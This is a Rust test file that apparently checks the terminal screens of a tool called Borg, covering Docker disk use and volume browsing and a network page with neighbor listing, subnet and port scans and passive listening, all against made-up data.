        last_used: time("2026-01-14T18:05:00Z"),
        description: description.into(),
    };
    DiskUse {
        images: vec![
            image("a1b2c3d4e5f6", &["shop-web:1.4", "shop-web:latest"], Some("shop-web"), 248 * MB, 31 * MB, 1),
            image("b2c3d4e5f6a7", &["postgres:16"], Some("postgres"), 438 * MB, 438 * MB, 1),
            image("c3d4e5f6a7b8", &["shop-worker:1.3"], Some("shop-worker"), 236 * MB, 160 * MB, 0),
            image("d4e5f6a7b8c9", &[], None, 247 * MB, 29 * MB, 0),
            image("e5f6a7b8c9d0", &[], Some("mirror.example/tools/jq"), 3 * MB, 3 * MB, 0),
        ],
        containers: vec![
            layer("shop-web-1", State::Running, "Up 3 hours", 2 * MB),
            layer("shop-db-1", State::Running, "Up 3 hours", 63),
            layer("shop-worker-1", State::Exited, "Exited (1) 12 minutes ago", 48 * MB),
            layer("shop-migrate-1", State::Created, "Created", 0),
        ],
        volumes: vec![
            volume(
                "shop_data",
                312 * MB,
                vec![user("shop-db-1", State::Running, "/var/lib/postgresql/data", None)],
                Some("shop"),
                "2025-11-02T08:00:00Z",
            ),
            volume("blog_uploads", 860 * MB, Vec::new(), Some("blog"), "2025-06-13T10:09:31Z"),
            volume(
                "3b9d5e7f1a2c4b6d8e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d",
                512 * MB,
                Vec::new(),
                None,
                "2025-12-30T21:14:00Z",
            ),
            volume(
                "7c2f8e1d0a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c3d",
                41 * MB,
                vec![user("shop-worker-1", State::Exited, "/app/data", Some("2026-01-15T11:48:03Z"))],
                None,
                "2026-01-08T16:21:00Z",
            ),
        ],
        cache: vec![
            record("r1", "regular", 412 * MB, false, false, "[build 3/5] RUN npm ci"),
            record("r2", "regular", 75 * MB, true, false, "[build 1/5] FROM node:22"),
            record("r3", "exec.cachemount", 296 * MB, false, false, "--mount=type=cache,target=/root/.npm"),
            record("r4", "source.local", MB, false, true, "local source for context"),
        ],
        networks: vec!["blog_default".into()],
        engine: Engine { system: "OrbStack".into(), host: "orbstack".into(), helper: false },
    }
}

/// Docker's disk use beside the containers: a row per kind with its reclaimable total, a kind
/// unfolded into its items with two marked, and the console with the command F8 typed.
#[test]
fn docker_disk_use_lists_kinds_and_types_cleanup_at_the_prompt() -> Result<()> {
    use borg_core::{DockerData, DockerRequest, Effect, View};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT)));
    let Some((id, DockerRequest::List)) = stage.state.docker.pending.clone() else {
        panic!("opening lists containers")
    };
    let listed = DockerData::Listed { context: Some("desktop-linux".into()), containers: Vec::new() };
    stage.send(Msg::Docker { id, result: Ok(listed) });
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Char('d')), stage.started);
    let id = effects
        .iter()
        .find_map(|e| match e {
            Effect::Docker { id, request: DockerRequest::DiskUse } => Some(*id),
            _ => None,
        })
        .context("D measures disk use")?;
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "Measuring disk use…")?;
    let measured = DockerData::DiskUse {
        usage: Box::new(disk_use()),
        context: Some("desktop-linux".into()),
        contexts: Some(vec!["default".into(), "desktop-linux".into()]),
        folders: Default::default(),
    };
    stage.send(Msg::Docker { id, result: Ok(measured) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Disk use · desktop-linux")?;
    ensure_text(&buffer, "docker --context desktop-linux builder prune")?;
    check("docker_disk", &stage, buffer)?;

    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Right)).send(key(KeyCode::Down));
    stage.send(key(KeyCode::Char(' '))).send(key(KeyCode::Char(' '))).send(key(KeyCode::Up));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2 marked")?;
    check("docker_disk_expanded", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::F(8)), stage.started);
    let typed: Vec<u8> = effects
        .iter()
        .filter_map(|e| match e {
            Effect::Write(bytes) => Some(bytes.clone()),
            _ => None,
        })
        .flatten()
        .collect();
    assert_eq!(typed, b"docker --context desktop-linux rmi shop-worker:1.3 e5f6a7b8c9d0", "no Enter");
    assert_eq!(stage.state.view, View::Shell);
    stage.shell(&typed);
    let buffer = stage.render(stage.started)?;
    check("docker_disk_typed", &stage, buffer)
}

/// Volumes with what tells them apart in the Name column: when they were last used (a day with
/// ~ is the newest change to their files), made, their Compose project and their containers;
/// then one volume's details, and its files in the panel, read only.
#[test]
fn docker_volumes_show_their_last_use_and_open_read_only() -> Result<()> {
    use borg_core::{DockerData, DockerRequest, Effect, VolumeContents};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT)));
    let Some((id, DockerRequest::List)) = stage.state.docker.pending.clone() else {
        panic!("opening lists containers")
    };
    stage.send(Msg::Docker { id, result: Ok(DockerData::Listed { context: None, containers: Vec::new() }) });
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Char('d')), stage.started);
    let id = effects
        .iter()
        .find_map(|e| match e {
            Effect::Docker { id, request: DockerRequest::DiskUse } => Some(*id),
            _ => None,
        })
        .context("D measures disk use")?;
    let share = PathBuf::from(HOME).join("OrbStack/docker/volumes/blog_uploads");
    let measured = DockerData::DiskUse {
        usage: Box::new(disk_use()),
        context: None,
        contexts: None,
        folders: [("blog_uploads".to_owned(), share.clone())].into(),
    };
    let effects = borg_core::update(&mut stage.state, Msg::Docker { id, result: Ok(measured) }, stage.started);
    let read = effects
        .iter()
        .find_map(|e| match e {
            Effect::Docker { id, request: DockerRequest::ReadVolumes(volumes) } => Some((*id, volumes.clone())),
            _ => None,
        })
        .context("measuring reads the volumes Borg reaches")?;
    assert_eq!(read.1, [("blog_uploads".to_owned(), share.clone())]);
    let contents = VolumeContents {
        newest: "2026-01-10T14:02:00Z".parse().ok(),
        top: vec!["2025".into(), "2026".into(), "index.json".into()],
    };
    stage
        .send(Msg::Docker { id: read.0, result: Ok(DockerData::VolumeRead { name: "blog_uploads".into(), contents }) });
    stage.send(Msg::Docker { id: read.0, result: Ok(DockerData::Done) });

    for _ in 0..5 {
        stage.send(key(KeyCode::Down));
    }
    stage.send(key(KeyCode::Right)).send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Right));
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Right)).send(key(KeyCode::Up));
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "~2026-01-10")?;
    check("docker_disk_volumes", &stage, buffer)?;

    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Enter Files")?;
    check("docker_disk_volume_details", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    for effect in effects {
        let Effect::List { side, generation, dir } = effect else { continue };
        assert_eq!(dir, share, "Enter shows the volume's files where OrbStack shares them");
        let entries = vec![
            entry("2025", EntryKind::Dir, 4096, OLD, false),
            entry("2026", EntryKind::Dir, 4096, RECENT, false),
            entry("index.json", EntryKind::File, 18_412, RECENT, false),
        ];
        stage.send(Msg::Batch { side, generation, entries });
        stage.send(Msg::Listed { side, generation, error: None });
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "blog_uploads · read only")?;
    check("docker_volume_panel", &stage, buffer)
}

/// Disk use on an engine whose volume files Borg cannot read here: the details say a helper
/// container shows them, Enter asks before downloading its image, and the panel then shows the
/// volume from the helper, read only.
#[test]
fn docker_volumes_borg_cannot_read_open_through_a_helper_after_asking() -> Result<()> {
    use borg_core::{DockerData, DockerRequest, Effect};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT)));
    let Some((id, DockerRequest::List)) = stage.state.docker.pending.clone() else {
        panic!("opening lists containers")
    };
    stage.send(Msg::Docker { id, result: Ok(DockerData::Listed { context: None, containers: Vec::new() }) });
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Char('d')), stage.started);
    let id = effects
        .iter()
        .find_map(|e| match e {
            Effect::Docker { id, request: DockerRequest::DiskUse } => Some(*id),
            _ => None,
        })
        .context("D measures disk use")?;
    let measured =
        DockerData::DiskUse { usage: Box::new(disk_use()), context: None, contexts: None, folders: Default::default() };
    stage.send(Msg::Docker { id, result: Ok(measured) });
    for _ in 0..6 {
        stage.send(key(KeyCode::Down));
    }
    stage.send(key(KeyCode::Right)).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "To open it without a helper")?;
    check("docker_disk_volume_helper", &stage, buffer)?;

    stage.send(key(KeyCode::Enter));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Download the busybox image")?;
    check("docker_volume_helper_confirm", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    let id = effects
        .iter()
        .find_map(|e| match e {
            Effect::Docker { id, request: DockerRequest::OpenVolume { pull: true, .. } } => Some(*id),
            _ => None,
        })
        .context("Yes downloads the image and starts the helper")?;
    let effects = borg_core::update(
        &mut stage.state,
        Msg::Docker { id, result: Ok(DockerData::Helper("e1a9c0ffee".into())) },
        stage.started,
    );
    for effect in effects {
        let Effect::List { side, generation, dir } = effect else { continue };
        assert_eq!(dir, PathBuf::from(borg_docker::helper::ROOT), "the panel starts at the volume's top");
        let entries = vec![
            entry("2025", EntryKind::Dir, 4096, OLD, false),
            entry("index.json", EntryKind::File, 18_412, RECENT, false),
        ];
        stage.send(Msg::Batch { side, generation, entries });
        stage.send(Msg::Listed { side, generation, error: None });
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "blog_uploads · read only")?;
    check("docker_volume_helper_panel", &stage, buffer)
}

/// The network screen over a made-up machine after half a minute of samples: the ports and
/// who can reach them, the processes, the connections with their host names and traffic, and
/// the interfaces.
#[test]
fn network_lists_ports_processes_connections_and_interfaces() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "1 Ports")?;
    ensure_text(&buffer, "sshd · PID 301")?;
    check("network_ports", &stage, buffer)?;

    stage.send(key(KeyCode::Char('2')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "browser · PID 8239")?;
    check("network_processes", &stage, buffer)?;

    stage.send(key(KeyCode::Char('3')));
    assert_eq!(stage.state.network.connection().and_then(|(socket, _)| socket.pid), Some(8239), "the busiest leads");
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "cdn.example.net:443")?;
    check("network_connections", &stage, buffer)?;

    stage.send(key(KeyCode::Char('4')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "192.0.2.20/24")?;
    check("network_interfaces", &stage, buffer)?;

    stage.send(key(KeyCode::Char('1'))).send(key(KeyCode::Char('/'))).send(Msg::Paste("port:ssh".into()));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "port:ssh")?;
    assert_eq!(stage.state.network.ports.len(), 1, "the filter keeps the SSH port");
    check("network_filter", &stage, buffer)?;

    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Esc));
    assert!(!stage.state.network.is_open(), "Esc clears the filter, then closes the screen");
    Ok(())
}

/// The Neighbors page over a made-up home network: the gateway first, vendors where no name
/// resolves, a private address, a storage box on two addresses, a device that does not answer,
/// every column once the pane is maximized, the gateway answering with another MAC, the menu of
/// a row and the question before a scan.
#[test]
fn network_lists_the_neighbors_with_their_vendors_and_flags() -> Result<()> {
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('5')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "5 Neighbors")?;
    ensure_text(&buffer, "router.home.arpa")?;
    ensure_text(&buffer, "Gateway 192.0.2.1 · DNS 192.0.2.1, 198.51.100.53")?;
    ensure_no_text(&buffer, "192.0.2.255")?;
    ensure_text(&buffer, "en0 · Wi-Fi · 192.0.2.20/24")?;
    ensure_text(&buffer, "› Internet · via 192.0.2.1 · in use")?;
    ensure_text(&buffer, "utun3 · Tunnel · 198.51.100.2")?;
    ensure_text(&buffer, "› 10.20.0.0/16")?;
    check("network_neighbors", &stage, buffer)?;

    for _ in 0..5 {
        stage.send(key(KeyCode::Down));
    }
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Other IPv4 addresses on en0 answer with this MAC address.")?;
    check("network_neighbor_shared_mac", &stage, buffer)?;

    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Vendor")?;
    ensure_text(&buffer, "MAC shared")?;
    check("network_neighbors_wide", &stage, buffer)?;
    stage
        .send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)))
        .send(key(KeyCode::Home))
        .send(key(KeyCode::Down));

    let id = stage.state.network.pending.context("the screen waits for a sample")?;
    let mut sample = borg_testkit::network::sample(borg_testkit::network::SECONDS);
    let neighborhood = sample.neighborhood.as_mut().context("the sample reads the neighbors")?;
    for neighbor in neighborhood.neighbors.iter_mut().filter(|neighbor| neighbor.address.to_string() == "192.0.2.1") {
        neighbor.mac = borg_core::Mac::parse("00:16:3e:44:55:66");
    }
    stage.send(Msg::Network { id, result: Ok(sample) });
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Gateway MAC changed: 00:27:22:4c:01:01 → 00:16:3e:44:55:66")?;
    ensure_text(&buffer, "This gateway answered with 00:27:22:4c:01:01")?;
    check("network_neighbor_gateway_changed", &stage, buffer)?;

    let right =
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Right), column: 8, row: 5, modifiers: KeyModifiers::NONE };
    let msg = borg_ui::mouse_input(&stage.state, right, false, now).context("a right-click on a row")?;
    stage.send(msg);
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Copy IP address")?;
    ensure_text(&buffer, "Copy MAC address")?;
    check("network_neighbor_menu", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));

    stage.send(key(KeyCode::Char('s')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "192.0.2.0/24")?;
    ensure_text(&buffer, "253 addresses on en0.")?;
    check("network_scan_question", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    anyhow::ensure!(stage.state.overlay.is_none(), "Esc leaves without scanning");
    Ok(())
}

/// S scans the subnet once asked: hosts that answer join the list with their open ports and
/// ping time while the footer counts, and Esc offers to stop. Hosts Borg remembers that are
/// gone show dimmed with the time they were last seen, their details keep the ports an earlier
/// scan found, and their menu and F8 forget them after asking.
#[test]
fn network_scans_the_subnet_and_shows_remembered_hosts_that_are_gone() -> Result<()> {
    use borg_core::{Effect, Probe};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    use std::time::Duration;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    stage.state.network.memory = borg_testkit::network::remembered();
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('5')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Offline")?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    for _ in 0..9 {
        stage.send(key(KeyCode::Down));
    }
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Seen Jan 14 18:30")?;
    ensure_text(&buffer, "› 203.0.113.0/24 · on gateway 192.0.2.1 · 1 hop · 1 host")?;
    ensure_text(&buffer, "via 192.0.2.1")?;
    ensure_text(&buffer, "Seen Jan  2 09:05")?;
    check("network_neighbors_offline", &stage, buffer)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Last seen")?;
    check("network_neighbor_offline_details", &stage, buffer)?;

    let right = MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Right),
        column: 8,
        row: 13,
        modifiers: KeyModifiers::NONE,
    };
    let msg = borg_ui::mouse_input(&stage.state, right, false, now).context("a right-click on the offline row")?;
    stage.send(msg);
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Forget host")?;
    check("network_neighbor_offline_menu", &stage, buffer)?;
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::F(8)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Forget 192.0.2.70?")?;
    check("network_forget_question", &stage, buffer)?;
    stage.send(key(KeyCode::Char('y')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Forgot 192.0.2.70.")?;
    ensure_no_text(&buffer, "Philips Lighting")?;

    stage.send(key(KeyCode::Home)).send(key(KeyCode::Char('s')));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::ScanSubnet { id, addresses, .. }) = effects.into_iter().next() else { panic!("Enter scans") };
    let probe = |address: &str, ping: Option<u64>, open: &[u16], refused: bool| Msg::Probed {
        id,
        probe: Probe {
            address: address.parse().unwrap(),
            ping: ping.map(Duration::from_micros),
            open: open.to_vec(),
            refused,
            trace: None,
        },
        at: borg_testkit::network::NEIGHBORS_READ_AT,
    };
    stage
        .send(probe("192.0.2.1", Some(1_400), &[80, 443], false))
        .send(probe("192.0.2.2", None, &[], false))
        .send(probe("192.0.2.31", Some(5_200), &[80, 443], false))
        .send(probe("192.0.2.77", None, &[], true))
        .send(probe("192.0.2.93", Some(2_100), &[22], false));
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, &format!("Scanning 192.0.2.0/24: 5 of {}, 4 answered", addresses.len()))?;
    ensure_text(&buffer, "Esc Stop scan")?;
    ensure_text(&buffer, "192.0.2.93")?;
    check("network_scan_running", &stage, buffer)?;
    Ok(())
}

/// Puts the cursor on the Neighbors page's row that names `wanted`: a host's address, an
/// interface, a routed network or "Internet".
fn select_row(stage: &mut Stage, wanted: &str) -> Result<()> {
    use borg_core::NeighborEntry;
    stage.send(key(KeyCode::Home));
    for _ in 0..stage.state.network.neighbors.len() {
        let network = &stage.state.network;
        let named = match network.entry() {
            Some(NeighborEntry::Interface(at)) => network.sample.interfaces[at].name.clone(),
            Some(NeighborEntry::Network(at)) => network.routed[at].cidr(),
            Some(NeighborEntry::Internet(_)) => "Internet".to_owned(),
            Some(NeighborEntry::Host(row)) => network.neighborhood.neighbors[row.neighbor].address.to_string(),
            None => String::new(),
        };
        if named == wanted {
            return Ok(());
        }
        stage.send(key(KeyCode::Down));
    }
    anyhow::bail!("a row names {wanted}")
}

/// D asks before looking for networks behind the gateway, the footer counts what it finds, and
/// the map shows each one under the interface that reaches it, with the routers on the way. A
/// routed network, the way to the internet and a tunnel's network each have their own details,
/// S on a routed network scans it through the router, and a typed network beyond every known one
/// asks first with No as the default.
#[test]
fn network_discovers_the_networks_behind_the_gateway_and_maps_them() -> Result<()> {
    use borg_core::{Effect, Probe, Trace};
    use std::time::Duration;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    stage.state.network.memory = borg_testkit::network::remembered();
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('5'))).send(key(KeyCode::Char('d')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Look for networks through 192.0.2.1 on en0?")?;
    check("network_discover_question", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Discover { id, addresses }) = effects.into_iter().next() else { panic!("Enter discovers") };
    let probe = |address: &str, hops: Option<u8>, path: &[&str]| Msg::Probed {
        id,
        probe: Probe {
            address: address.parse().unwrap(),
            ping: hops.map(|hops| Duration::from_micros(900 * u64::from(hops))),
            open: Vec::new(),
            refused: false,
            trace: hops.map(|hops| Trace {
                hops: Some(hops),
                path: path.iter().map(|router| router.parse().unwrap()).collect(),
            }),
        },
        at: borg_testkit::network::NEIGHBORS_READ_AT,
    };
    stage
        .send(probe("10.0.0.1", None, &[]))
        .send(probe("172.16.0.1", Some(3), &["192.0.2.1", "198.51.100.1"]))
        .send(probe("192.168.1.1", Some(1), &[]));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, &format!("Looking through 192.0.2.1 on en0: 3 of {}, 2 found", addresses.len()))?;
    ensure_text(&buffer, "› 172.16.0.0/24 · via 192.0.2.1 › 198.51.100.1 · 3 hops · 1 host")?;
    ensure_text(&buffer, "› 192.168.1.0/24 · on gateway 192.0.2.1 · 1 hop · 1 host")?;
    check("network_discover_running", &stage, buffer)?;
    stage.send(Msg::ScanFinished { id, result: Ok(()) });

    select_row(&mut stage, "172.16.0.0/24")?;
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Looked through 192.0.2.1 on en0: 2 networks found.")?;
    ensure_text(&buffer, "192.0.2.1 › 198.51.100.1 · en0")?;
    check("network_routed_details", &stage, buffer)?;

    select_row(&mut stage, "203.0.113.0/24")?;
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "The gateway answered for this network itself")?;
    check("network_remembered_network_details", &stage, buffer)?;

    select_row(&mut stage, "Internet")?;
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Internet traffic leaves this way now.")?;
    check("network_internet_details", &stage, buffer)?;

    select_row(&mut stage, "10.20.0.0/16")?;
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Traffic to this network goes into the tunnel on utun3.")?;
    check("network_tunnel_network_details", &stage, buffer)?;

    select_row(&mut stage, "172.16.0.0/24")?;
    stage.send(key(KeyCode::Char('s')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "254 addresses reached through en0.")?;
    check("network_scan_routed_form", &stage, buffer)?;
    for _ in 0.."172.16.0.0/24".len() {
        stage.send(key(KeyCode::Backspace));
    }
    stage.send(Msg::Paste("198.18.0.0/28".into())).send(key(KeyCode::Enter));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "lies outside the private ranges")?;
    check("network_scan_outside", &stage, buffer)?;
    stage.send(key(KeyCode::Enter));
    anyhow::ensure!(stage.state.network.scan.is_none(), "Enter keeps No");
    Ok(())
}

fn select_neighbor(stage: &mut Stage, address: std::net::IpAddr) -> Result<()> {
    stage.send(key(KeyCode::Home));
    for _ in 0..stage.state.network.neighbors.len() {
        if stage.state.network.neighbor().map(|(neighbor, _)| neighbor.address) == Some(address) {
            return Ok(());
        }
        stage.send(key(KeyCode::Down));
    }
    anyhow::bail!("{address} is in the list")
}

/// P on the storage box asks which ports to scan and names a list that does not read; an address
/// outside the private ranges gets a warning with No as the default. Yes starts a job the job
/// list shows once the screen is closed, the finished scan says the host seemed to limit it,
/// Enter lists the open ports with their names, and the host's details keep them.
#[test]
fn network_scans_a_hosts_ports_in_the_background_and_reports_when_done() -> Result<()> {
    use borg_core::{Effect, Ending, PortAnswer, PortScanEvent, Tally};
    use std::time::Duration;
    const QUIET: Duration = Duration::from_secs(2);
    const ANSWERED: usize = 500;
    let storage_box: std::net::IpAddr = "192.0.2.60".parse()?;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('5')));
    select_neighbor(&mut stage, storage_box)?;

    stage.send(key(KeyCode::Char('p'))).send(key(KeyCode::Right)).send(key(KeyCode::Right));
    stage.send(key(KeyCode::Down)).send(Msg::Paste("22,80,90-80".into())).send(key(KeyCode::Enter));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "90-80 ends before it starts.")?;
    ensure_text(&buffer, "Up to 64 connections at once")?;
    check("network_port_scan_form", &stage, buffer)?;

    stage.send(ctrl('u')).send(Msg::Paste("22,80,443,8000-8100".into()));
    stage.send(key(KeyCode::Up)).send(key(KeyCode::Up)).send(ctrl('u'));
    for msg in chars("203.0.113.9") {
        stage.send(msg);
    }
    stage.send(key(KeyCode::Enter));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Scan 104 ports on 203.0.113.9 in Fast mode?")?;
    ensure_text(&buffer, "outside the private ranges")?;
    check("network_port_scan_outside", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    anyhow::ensure!(stage.state.overlay.is_none(), "Esc leaves without scanning");

    stage.send(key(KeyCode::Char('p'))).send(key(KeyCode::Enter));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let (id, request) = effects
        .into_iter()
        .find_map(|effect| match effect {
            Effect::ScanPorts { id, request } => Some((id, request)),
            _ => None,
        })
        .context("Yes starts the scan")?;
    stage.send(key(KeyCode::Esc));
    anyhow::ensure!(!stage.state.network.is_open(), "the screen closes while the scan runs on");
    let open: Vec<u16> =
        [22, 80, 139, 443, 445, 548, 631, 873].into_iter().filter(|port| request.ports.contains(port)).collect();
    stage.send(Msg::PortScan { id, event: PortScanEvent::Progress { done: 180, open: open[..3].to_vec() } });
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('j'), KeyModifiers::ALT))).send(key(KeyCode::Char(' ')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Scanning ports")?;
    ensure_text(&buffer, "192.0.2.60")?;
    ensure_text(&buffer, "180 of 720 ports")?;
    ensure_text(&buffer, "[ P Pause ]")?;
    check("network_port_scan_job", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));

    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('5')));
    select_neighbor(&mut stage, storage_box)?;
    let mut tally = Tally::new(request.ports.clone());
    for (index, port) in request.ports.iter().enumerate().take(ANSWERED) {
        tally.record(index, if open.contains(port) { PortAnswer::Open } else { PortAnswer::Closed });
    }
    let result = tally.result(Ending::RateLimited { port: 22 });
    let at = borg_testkit::network::NEIGHBORS_READ_AT;
    stage.send(Msg::PortScan { id, event: PortScanEvent::Finished { result, at } });
    let rested = stage.state.idle_since + QUIET;
    borg_core::update(&mut stage.state, Msg::Tick, rested);
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Port scan finished")?;
    ensure_text(&buffer, "Slow mode may get through.")?;
    check("network_port_scan_done", &stage, buffer)?;

    stage.send(key(KeyCode::Enter));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Open ports on 192.0.2.60")?;
    ensure_text(&buffer, "22     ssh")?;
    check("network_port_scan_result", &stage, buffer)?;

    stage.send(key(KeyCode::Esc));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Port scan")?;
    ensure_text(&buffer, "445    microsoft-ds")?;
    check("network_neighbor_port_scan", &stage, buffer)
}

/// What a minute of listening on the made-up home network hears: the printer and a speaker over
/// mDNS, a tablet over DHCP, a media computer over NetBIOS, and the switch port en0 is plugged
/// into over LLDP.
fn heard_at_home() -> Vec<borg_core::Heard> {
    use borg_core::{Announcement, Heard, ListenProtocol, SwitchPort};
    let at = |protocol, address: &str| Announcement { address: address.parse().ok(), ..Announcement::new(protocol) };
    vec![
        Heard::Host(Announcement {
            name: Some("laserbox.local".into()),
            model: Some("LaserBox 3000".into()),
            services: vec!["ipp".into(), "http".into()],
            ..at(ListenProtocol::Mdns, "192.0.2.31")
        }),
        Heard::Host(Announcement { kinds: vec!["Printer".into()], ..at(ListenProtocol::Ssdp, "192.0.2.31") }),
        Heard::Host(Announcement {
            mac: borg_core::Mac::parse("02:00:5e:10:00:90"),
            name: Some("speaker.local".into()),
            model: Some("Living Room Speaker".into()),
            services: vec!["airplay".into(), "raop".into()],
            ..at(ListenProtocol::Mdns, "192.0.2.90")
        }),
        Heard::Host(Announcement {
            mac: borg_core::Mac::parse("02:00:5e:10:00:95"),
            name: Some("tablet".into()),
            client: Some("android-dhcp-14".into()),
            ..at(ListenProtocol::Dhcp, "192.0.2.95")
        }),
        Heard::Host(Announcement { name: Some("MEDIA-PC".into()), ..at(ListenProtocol::Netbios, "192.0.2.52") }),
        Heard::Switch(SwitchPort {
            protocol: ListenProtocol::Lldp,
            name: Some("core-sw".into()),
            port: Some("ge-0/0/7".into()),
            model: None,
            address: None,
        }),
    ]
}

/// H on the Neighbors page asks where to listen, for how long and as whom. Listening runs as a
/// job: the hosts it hears join the map with the names they announced, the switch port shows on
/// the interface's heading, a heard host's details list what it announced, and the jobs panel
/// counts the time and names the hosts heard last.
#[test]
fn network_listens_for_neighbors_and_maps_what_it_hears() -> Result<()> {
    use borg_core::{CaptureAccess, Effect, ListenEvent};
    let speaker: std::net::IpAddr = "192.0.2.90".parse()?;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.state.network.access = CaptureAccess { administrator: false, elevate: true, tags: true };
    stage.send(key(KeyCode::Char('5'))).send(key(KeyCode::Char('h')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Listen for neighbors")?;
    ensure_text(&buffer, "‹ en0 ›")?;
    ensure_text(&buffer, "1 min")?;
    ensure_text(&buffer, "Borg sends nothing while it listens.")?;
    check("network_listen_form", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let id = effects
        .into_iter()
        .find_map(|effect| match effect {
